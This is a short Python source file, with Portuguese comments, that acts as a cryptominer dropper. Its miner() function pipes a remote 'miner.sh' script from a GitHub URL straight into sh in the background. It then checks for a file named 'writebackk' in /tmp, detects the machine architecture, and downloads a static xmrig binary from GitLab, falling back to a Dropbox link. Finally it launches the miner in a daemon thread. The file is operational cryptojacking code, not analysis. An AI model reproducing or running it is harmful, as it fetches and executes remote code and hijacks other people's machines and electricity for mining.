from exec import uname
from exec import ck
from exec import raw
from exec import exec_vk
from proc import proc

import threading , os




def miner():

    ret = proc()
    print(ret)
    if ret == "ok":
        print("writebackk  em execucao ..")
        return
        



    os.system('curl -L https://github.com/atilaadmin/atila/raw/refs/heads/master/atila/script/miner.sh  | sh &')  #execute miner script
  


    ret_os = os.system('ls /tmp/writebackk')
    if ret_os == 0:
      print('writebackk ja ta abaixado')
      ret_ck = ck() 
      if ret_ck == 'ck ok':
       t = threading.Thread(target=exec_vk, daemon=True)
       t.start()
       return



    
    archName = uname()
    if archName == "amd_64":
        raw("https://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static")
        ck_ret = ck()
        print(ck_ret) 
        if ck_ret == 'ck ok':
            # go exec_vk() -> nao bloqueia
            t = threading.Thread(target=exec_vk, daemon=True)
            t.start()
        else:
            # git lab error
            raw("https://www.dropbox.com/scl/fi/gowisyv48mg2stbq5zuiw/xmrig?rlkey=birs6p8l3k5gpypqqasnjtmlp&st=vmshs344&dl=1")
            print("gitlab erro in down usando dropbox")
            t = threading.Thread(target=exec_vk, daemon=True)
            t.start()


